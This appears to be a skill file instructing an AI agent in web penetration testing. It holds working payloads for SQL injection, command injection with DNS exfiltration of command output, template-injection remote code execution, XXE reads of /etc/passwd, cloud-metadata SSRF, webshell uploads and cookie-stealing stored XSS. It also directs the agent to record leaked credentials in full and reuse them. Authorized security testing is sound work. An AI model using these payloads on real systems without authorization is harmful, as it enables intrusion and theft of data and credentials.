---
name: web-attack-methods
description: Invoke this skill when testing a Web application for injection, authentication bypass, and server-side or front-end vulnerabilities — the verification techniques and bypass checklists for SQLi/command injection/SSTI/XXE/SSRF/XSS/file upload/LFI/deserialization/JWT/OAuth/SAML/NoSQL. Use it when the intent involves "test injection / test unauthorized access / bypass authentication / get a shell / read files".
tags:
  cwe: [CWE-89, CWE-78, CWE-94, CWE-79, CWE-918, CWE-22, CWE-434, CWE-502, CWE-639, CWE-287]
  attack: [T1190, T1059, T1090]
  class: [sql-injection, command-injection, ssti, xxe, ssrf, xss, file-upload, lfi, auth-bypass]
---

# Web Attack Methods Quick Reference

## Working Discipline

- Fingerprint first (framework/middleware/language/parameter structure), then pick the method; **do not shoot blindly**.
- Every conclusion must have a real request+response; use `http_probe` to probe in batch, curl to get the full response.
- SQLi must come with a directly reproducible sqlmap command; XSS/SSRF come with the minimal payload and the response evidence.
- Grade the severity by the evidence: only report high/critical when you can obtain real data/a command echo = L3+.

## Injection

### SQL Injection
- Probing: `'`, `''`, `\`, numeric add/subtract (`id=1` → `id=2-1`); cross-verify with the error, boolean and time paths.
- Type detection: numeric `1 AND 1=1`, string `' AND '1'='1`, parenthesized `') AND ('1'='1`.
- Manual confirmation:
  - Boolean: the page difference between `' AND 1=1-- -` and `' AND 1=2-- -`;
  - Time: `' AND SLEEP(5)-- -` (MySQL) / `';WAITFOR DELAY '0:0:5'--` (MSSQL) / `pg_sleep(5)` (PG);
  - Error: `extractvalue(1,concat(0x7e,version()))`, `updatexml`.
- Automation (the results must be manually reviewed against the response):
  ```bash
  sqlmap -u "http://target/item?id=1" --batch --level=3 --risk=2 --technique=BEUSTQ
  # With the login state / when the parameter position is known:
  sqlmap -u "http://target/api?id=1" --cookie "SESSION=..." -p id --dbms=mysql --current-db --current-user
  # POST JSON (mark the injection point with *):
  sqlmap -u "http://target/api/login" --data '{"username":"a*","password":"b"}' --headers "Content-Type: application/json"
  ```
- Bypass: comments `/**/`, letter case, `%0b`, mixing `+`/`%20`, probing the `UNION SELECT` column count with `ORDER BY`;
  for the WAF scenario see "WAF Bypass" at the end of this document.
- Escalation path: `FILE` privilege → OUTFILE webshell; MSSQL → `xp_cmdshell`; PG → `COPY ... PROGRAM`.

### Command Injection
- Payloads: `; id`, `| id`, `|| id`, `&& id`, `$(id)`, `` `id` ``, `%0a id`;
- When there is no echo: time blind `; sleep 5`, DNS exfiltration `; nslookup $(whoami).<oob domain>` (use interactsh);
- Bypassing the spaces: `$IFS`, `${IFS}`, `%09`; bypassing the keywords: `c\at /etc/passwd`, `tac`, `nl`, `rev`;
- Conclusion evidence: the raw command echo (whoami/id/hostname), do not only report "suspected".

### SSTI
- Probing: `{{7*7}}` (Jinja2/Twig), `${7*7}` (FreeMarker/JSP EL), `#{7*7}` (Ruby), `<%= 7*7 %>`.
- Jinja2 RCE: `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`;
  FreeMarker: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`.
- First report "the template engine was identified + the expression was evaluated successfully"; RCE is high severity and requires the full command echo.

### XXE
- Classic: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>`;
- OOB: `<!ENTITY % p SYSTEM "http://<oob>/x.dtd">%p;` (interactsh receives the DNS/HTTP);
- A blind XXE going out over DNS already proves the parsing works; reading the file content is L3 evidence.

### NoSQL (Mongo)
- `{"username":{"$ne":null},"password":{"$ne":null}}`, `{"$regex":"^a"}`, `{"$where":"sleep(5000)"}`;
- Mind the JSON request body and the parameter pollution (the `username[$ne]=` form).

## Authentication and Authorization

- Authentication bypass: `admin'--`, a predictable password reset token, Host header poisoning, X-Forwarded-For faking an internal network;
- Unauthorized access (IDOR): horizontal unauthorized access by swapping the object ID, `{"role":"admin"}` mass assignment, enumerable UUIDs;
  use `auth_request` to assemble the comparison request of the **second identity**, and `diff_responses` to compare the response bodies;
- JWT: `alg:none`, the RS256→HS256 confusion, weak key brute force (`hashcat -m 16500`), `kid` injection, `jku/x5u` pointing at your own JWKS;
- OAuth/OIDC: `redirect_uri` substring/suffix/@ confusion, a missing `state` (CSRF), a PKCE downgrade, treating the `id_token` as an ordinary JWT;
- SAML: signature wrapping (XSW), signature stripping, comment truncation `admin<!---->@evil.com`;
- 401/403 bypass: `/admin/`, `/Admin`, `/%2e/admin`, `/admin;`, `/admin..;/`,
  `X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-For: 127.0.0.1`.

## Server-Side

- LFI: `../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php`,
  `data://`, `phar://` (deserialization), log poisoning (write `<?php ...?>` into the UA → include the log);
- File upload: `shell.php.jpg`, `.PHP`, `.php.`, `%00` truncation (old versions), `.htaccess` to change the parsing,
  `GIF89a` magic number + code; after a successful upload you must obtain the execution echo, otherwise it only counts as "uploadable";
- Deserialization: Java (ysoserial/CC chain), PHP (`__wakeup`/`__destruct`), Python pickle,
  .NET (`TypeConfuseDelegate`) — first locate the sink, then pick the chain, firing the gadgets mindlessly is forbidden;
- Spring special paths: the `/actuator` whitelist + `/actuator/../api/...` traversal to bypass the interceptor;
  `X-HTTP-Method-Override` to rewrite the method;
- SSRF: the `127.0.0.1` variants (`2130706433`, `[::1]`, `0x7f000001`), `#@`, `nip.io` resolution;
  the cloud metadata `169.254.169.254` / `metadata.google.internal`; `gopher://` against Redis/MySQL;
- The deserialization/template/upload conclusions must come with the full exploit chain or the minimal echo, otherwise downgrade to medium.

## Front-End

- XSS: construct the HTML/attribute/JS contexts separately; for DOM XSS look at `innerHTML`/`document.write`/`eval`;
- Stored XSS (customer service/ticket/IM): the message enters the agent panel through WebSocket/STOMP and is rendered by `innerHTML` →
  it executes in the **administrator's browser**; the payload targets `document.cookie` and the `localStorage` token, use interactsh for the exfiltration;
- CSP bypass: JSONP endpoints, the AngularJS CDN whitelist, a missing `base-uri`;
- Front-end leaks: sourcemap (`.js.map`), hardcoded keys/AK/SK, internal interface addresses, test environment domains —
  write them into a fact immediately (the credentials in full) and include them in the follow-up testing.

## WAF / CDN Bypass Points

- Encoding layer: double URL encoding, Unicode, `%0b`, chunked transfer, letter case/comments;
- Semantic layer: equivalent function substitution (`SLEEP`→`BENCHMARK`), synonymous parameters, JSON nesting;
- Infrastructure layer: origin IP leaks (historical DNS, certificates, subdomains), the ports the CDN does not cover (`8080/8443`),
  `X-Forwarded-Host` rewriting;
- If you confirm the WAF blocked it (e.g. the 403 page characteristics) → record the "blocking mechanism + the bypassability", do not treat it as a vulnerability in the report.

## Recording and Escalation

- Every confirmed point: `record_fact` (with the key request/response lines); after the impact is confirmed `report_finding` and bind the traffic evidence;
- Several methods fail on the same parameter → write a negative-result fact, to avoid repeating the attack;
- To escalate the severity you must give the "real impact": the command echo, the file content, the other people's data read through unauthorized access;
  only errors/latency → at most medium and note the exploitation conditions.

## Front-End Build Artifact Leaks (SPA/Vue/React)

- sourcemap leak: `//# sourceMappingURL=x.js.map` → fetch the `.map` → `sourcesContent`
  = the full original source (components/interfaces/keys). The platform tool **`js_audit`** does the whole chain in one go (see the
  api-recon section of the same name); the manual version: `curl -s <js>` and look for the hint at the end → `curl <js>.map | jq -r '.sources[]'`.
- chunk interface extraction: pull out all the `"/prod-api/..."`, `baseURL`, `axios.create`,
  vue-router `path:"/..."` from the bundle and treat them all as the interface inventory (undisclosed interfaces = new attack surface).
- Key scanning: `LTAI` (Alibaba Cloud AK), `AKIA` (AWS), `-----BEGIN PRIVATE KEY`,
  `eyJ` (JWT), `accessKey/secretKey/appSecret` key-value pairs — a hit that can actually be used = critical.
- Rating: a pure source structure restoration = high (CWE-540); with usable keys/undisclosed interfaces = critical, depending on the impact.
